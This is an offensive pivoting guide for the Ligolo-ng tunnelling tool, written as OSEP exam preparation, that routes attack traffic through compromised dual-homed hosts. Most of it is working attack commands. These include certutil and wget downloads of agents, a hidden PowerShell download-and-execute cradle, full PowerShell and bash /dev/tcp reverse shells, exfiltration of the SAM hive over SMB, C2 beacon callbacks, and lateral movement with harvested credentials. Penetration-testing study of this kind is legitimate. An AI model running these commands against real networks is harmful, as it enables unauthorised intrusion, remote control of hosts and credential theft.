# Ligolo-ng Pivoting Guide — OSEP Exam Ready

## Network Scenario

```
┌───────────┐        ┌────────────────┐        ┌────────────────┐        ┌────────────┐
│   KALI    │        │  PIVOT HOST 1  │        │  PIVOT HOST 2  │        │   DC / DB  │
│ 192.168   │────────│  192.168.x.x   │────────│  172.16.x.x    │────────│  10.10.x.x │
│ .45.175   │  eth0  │  172.16.x.x    │  eth1  │  10.10.x.x     │  eth1  │  (targets) │
│           │        │  (dual-homed)  │        │  (dual-homed)  │        │            │
│ Adaptix   │        │  Agent 1       │        │  Agent 2       │        │            │
│ HTTP Srv  │        │                │        │                │        │            │
└───────────┘        └────────────────┘        └────────────────┘        └────────────┘
  CAN REACH ──────────► CAN'T REACH ──────────────────────────────────────────────►
```

---

## Installation

### Download on Kali

```bash
mkdir -p ~/osep_toolkit/ligolo && cd ~/osep_toolkit/ligolo

# Proxy (runs on Kali) — check latest release
wget https://github.com/nicocha30/ligolo-ng/releases/download/v0.8.2/ligolo-ng_proxy_0.8.2_linux_amd64.tar.gz
tar -xvf ligolo-ng_proxy_0.8.2_linux_amd64.tar.gz

# Agent — Windows (transfer to pivot hosts)
wget https://github.com/nicocha30/ligolo-ng/releases/download/v0.8.2/ligolo-ng_agent_0.8.2_windows_amd64.zip
unzip ligolo-ng_agent_0.8.2_windows_amd64.zip

# Agent — Linux
wget https://github.com/nicocha30/ligolo-ng/releases/download/v0.8.2/ligolo-ng_agent_0.8.2_linux_amd64.tar.gz
tar -xvf ligolo-ng_agent_0.8.2_linux_amd64.tar.gz

rm -f *.tar.gz *.zip
```

---

## Quick Start — Single Pivot

### Step 1: Kali Setup (once per session)

```bash
# Create TUN interface
sudo ip tuntap add user kali mode tun ligolo
sudo ip link set ligolo up

# Start proxy (listens for agent connections on 11601)
sudo ./proxy -selfcert -laddr 0.0.0.0:11601
```

### Step 2: Deploy Agent to Pivot Host

```powershell
# Windows — download agent
certutil -urlcache -f http://192.168.45.175/agent.exe C:\Windows\Tasks\agent.exe

# Connect back to Kali
C:\Windows\Tasks\agent.exe -connect 192.168.45.175:11601 -ignore-cert
```

```bash
# Linux — download agent
wget http://192.168.45.175/agent -O /tmp/agent && chmod +x /tmp/agent

# Connect back to Kali
/tmp/agent -connect 192.168.45.175:11601 -ignore-cert &
```

### Step 3: Start Tunnel (in Ligolo proxy console)

```
ligolo-ng » session                     # List agents
ligolo-ng » 1                           # Select agent

[Agent] » ifconfig                      # See target's networks
[Agent] » autoroute                     # Auto-setup routes
                                        # Select routes with spacebar, Enter to confirm
                                        # Choose "Create new interface" or "use existing"
                                        # Type 'y' to start
```

### Step 4: Manual Route (if autoroute doesn't work)

```bash
# Add route to the internal network the pivot can reach
sudo ip route add 172.16.130.0/24 dev ligolo
```

### Step 5: Use Tools Directly — NO PROXYCHAINS

```bash
# Everything works as if you're on the internal network
nmap -sT -Pn 172.16.130.5 -p 21,22,80,445,3389,5985
crackmapexec smb 172.16.130.0/24 -u admin -p 'P@ss' -d CORP
impacket-wmiexec CORP/admin:'P@ss'@172.16.130.5
evil-winrm -i 172.16.130.5 -u admin -p 'P@ss'
curl http://172.16.130.5
```

---

## Sending Adaptix Beacon Through Pivot

**The key problem:** Internal hosts can't reach your Kali IP directly. Use Ligolo listeners to forward traffic.

### Scenario: Beacon an Internal Host

```
KALI (192.168.45.175)                PIVOT (172.16.130.10)          TARGET (172.16.130.5)
   ┌──────────────┐                  ┌──────────────────┐           ┌──────────────┐
   │ Adaptix C2   │◄─── Ligolo ────│  Agent running    │           │  Target host │
   │ HTTP :80     │     tunnel      │  listener :80 ────│──────────│  downloads   │
   │              │                  │  → Kali :80       │  HTTP    │  cradle from │
   └──────────────┘                  └──────────────────┘           │  PIVOT IP    │
                                                                    └──────────────┘
```

### Step 1: Create Listener for HTTP Server

```
# In Ligolo proxy console:
# This makes PIVOT:80 forward to KALI:80
listener_add --addr 0.0.0.0:80 --to 127.0.0.1:80
```

### Step 2: Create Listener for Adaptix C2 Callback

```
# This makes PIVOT:443 forward to KALI:443 (or whatever your C2 port is)
listener_add --addr 0.0.0.0:443 --to 127.0.0.1:443
```

### Step 3: Update Cradle URL to Use Pivot IP

The internal target can reach the PIVOT (172.16.130.10) but NOT Kali.
So the cradle must point to the PIVOT's IP:

```powershell
# On internal target — cradle downloads from PIVOT IP (forwarded to Kali)
powershell -ep bypass -w hidden -c "IEX(New-Object Net.WebClient).DownloadString('http://172.16.130.10/ps_runner_cradle.ps1')"
```

### Step 4: Update Adaptix Listener

Your Adaptix C2 listener must accept connections from the pivot's IP. In your listener config, ensure the listener binds to `0.0.0.0` (all interfaces).

The callback chain:
```
Target → 172.16.130.10:443 → Ligolo tunnel → Kali:443 → Adaptix C2
```

### Step 5: Verify Listeners

```
ligolo-ng » listener_list
```

---

## File Transfer Through Pivot

### Kali → Internal Windows Host

```
# Step 1: Ligolo listener (PIVOT:8000 → Kali:80)
listener_add --addr 0.0.0.0:8000 --to 127.0.0.1:80

# Step 2: Python HTTP server on Kali
cd ~/osep_toolkit && python3 -m http.server 80

# Step 3: Download on internal host (use PIVOT IP)
certutil -urlcache -f http://172.16.130.10:8000/agent.exe C:\Windows\Tasks\agent.exe
# or
powershell iwr http://172.16.130.10:8000/beacon.exe -OutFile C:\Windows\Tasks\b.exe
```

### Internal Host → Kali (SMB)

```bash
# Step 1: SMB server on Kali
impacket-smbserver -smb2support -user test -password test share .

# Step 2: Ligolo listener (PIVOT:4445 → Kali:445)
listener_add --addr 0.0.0.0:4445 --to 127.0.0.1:445 --tcp

# Step 3: From internal host
net use \\172.16.130.10:4445\share /user:test test
copy C:\Windows\Tasks\sam.hive \\172.16.130.10:4445\share\
```

### Small Files — Base64 Method (Quickest)

```powershell
# On target: encode
certutil -encode C:\Windows\Tasks\sam.hive C:\Windows\Tasks\sam.b64
type C:\Windows\Tasks\sam.b64
# Copy output (without BEGIN/END CERTIFICATE lines)

# On Kali: decode
echo 'PASTE_BASE64_HERE' | base64 -d > sam.hive
```

---

## Reverse Shell Through Pivot

```
# Step 1: Ligolo listener (PIVOT:4444 → Kali:4444)
listener_add --addr 0.0.0.0:4444 --to 127.0.0.1:4444

# Step 2: Netcat listener on Kali
nc -lnvp 4444

# Step 3: Reverse shell on internal host → connect to PIVOT IP
```

PowerShell reverse shell (target connects to PIVOT IP):
```powershell
$client = New-Object System.Net.Sockets.TCPClient("172.16.130.10",4444)
$stream = $client.GetStream()
[byte[]]$bytes = 0..65535|%{0}
while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){
    $data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0,$i)
    $sendback = (iex $data 2>&1 | Out-String)
    $sendback2 = $sendback + "PS " + (pwd).Path + "> "
    $sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2)
    $stream.Write($sendbyte,0,$sendbyte.Length)
    $stream.Flush()
}
$client.Close()
```

Linux:
```bash
bash -i >& /dev/tcp/172.16.130.10/4444 0>&1
```

---

## Double Pivot (Three Networks)

```
Kali ──── Pivot1 (172.16.x.x) ──── Pivot2 (10.10.x.x) ──── Deep Target
```

### Step 1: First pivot is already running (from above)

### Step 2: Transfer agent to Pivot2

```
# Ligolo listener on Pivot1 for file transfer
listener_add --addr 0.0.0.0:8000 --to 127.0.0.1:80

# Download agent on Pivot2 (via Pivot1)
certutil -urlcache -f http://172.16.130.10:8000/agent.exe C:\Windows\Tasks\agent.exe
```

### Step 3: Connect Pivot2's agent BACK to Kali

The agent on Pivot2 must reach Kali's proxy (port 11601). Create a listener:

```
# On Pivot1's session — forward 11601 to Kali
listener_add --addr 0.0.0.0:11601 --to 127.0.0.1:11601
```

Then on Pivot2:
```powershell
# Connect through Pivot1 to reach Kali's proxy
C:\Windows\Tasks\agent.exe -connect 172.16.130.10:11601 -ignore-cert
```

### Step 4: New session appears in Ligolo

```
ligolo-ng » session                  # Now shows 2 agents
ligolo-ng » 2                        # Select Pivot2

[Agent: Pivot2] » ifconfig           # See the 10.10.x.x network
[Agent: Pivot2] » autoroute          # Add routes for deep network
```

### Step 5: Add route manually (if needed)

```bash
sudo ip route add 10.10.10.0/24 dev ligolo
```

### Step 6: Access deep targets directly

```bash
nmap -sT -Pn 10.10.10.5 -p 445,5985
impacket-psexec CORP/admin:'P@ss'@10.10.10.5
```

### Step 7: Listeners for deep targets

For C2 callbacks and file transfers from the deep network, create listeners on BOTH pivots:

```
# On Pivot2's session: forward deep target traffic
listener_add --addr 0.0.0.0:80 --to 127.0.0.1:80      # HTTP server
listener_add --addr 0.0.0.0:443 --to 127.0.0.1:443     # C2 callback
listener_add --addr 0.0.0.0:4444 --to 127.0.0.1:4444   # Reverse shells
```

Deep targets connect to Pivot2's IP → forwarded to Kali.

---

## Accessing Pivot's Localhost Services

```bash
# Ligolo maps 240.0.0.1 → agent's 127.0.0.1
sudo ip route add 240.0.0.1/32 dev ligolo

# Access localhost-only services on the pivot:
mysql -h 240.0.0.1 -P 3306 -u root -p
curl http://240.0.0.1:8080
```

| Target | Route Command | Connect To |
|--------|--------------|------------|
| Internal network hosts | `sudo ip route add 172.16.x.0/24 dev ligolo` | `172.16.x.x` |
| Pivot's localhost | `sudo ip route add 240.0.0.1/32 dev ligolo` | `240.0.0.1` |

---

## Troubleshooting

| Problem | Fix |
|---------|-----|
| Agent can't connect to proxy | Check firewall, verify port 11601 is open |
| `autoroute` doesn't work | Use manual: `sudo ip route add X.X.X.0/24 dev ligolo` |
| Route added but can't reach target | Verify tunnel is started: `start` in agent session |
| Connection drops / stale tunnel | Delete interface and recreate (see below) |
| Multiple tunnels interfere | Use separate TUN interfaces per pivot |
| Internal host can't download files | Verify listener is set up: `listener_list` |
| Beacon connects but no session | Check C2 listener port matches the Ligolo listener |

### Reset Stale Interface

```bash
# List interfaces
ip link show

# Delete stale ones
sudo ip link delete ligolo

# Recreate
sudo ip tuntap add user kali mode tun ligolo
sudo ip link set ligolo up

# Restart proxy
sudo ./proxy -selfcert -laddr 0.0.0.0:11601
```

---

## OSEP Exam Checklist — Pivoting

```
□ Start Ligolo proxy on Kali
□ Deploy agent to first pivot host
□ autoroute or manual route to internal network
□ Scan internal network (nmap -sT -Pn)
□ Set up listeners for:
  □ HTTP server (file transfer + cradle downloads)
  □ C2 callback port (Adaptix listener)
  □ Reverse shell port (if needed)
□ Lateral move to internal targets using:
  □ impacket with harvested creds/hashes
  □ ps_psexec.ps1 / WMI / WinRM
  □ DCOM methods
□ If second internal network found → deploy second agent → double pivot
□ Remember: Internal targets connect to PIVOT IP, not Kali IP
```

---

## Ligolo Command Quick Reference

| Command | Description |
|---------|-------------|
| `session` | List/select agents |
| `ifconfig` | Show agent's network interfaces |
| `autoroute` | Auto-configure routes (interactive) |
| `start` | Start tunnel |
| `stop` | Stop tunnel |
| `listener_add --addr IP:PORT --to IP:PORT` | Port forward through pivot |
| `listener_list` | Show active listeners |
| `listener_del <id>` | Remove a listener |
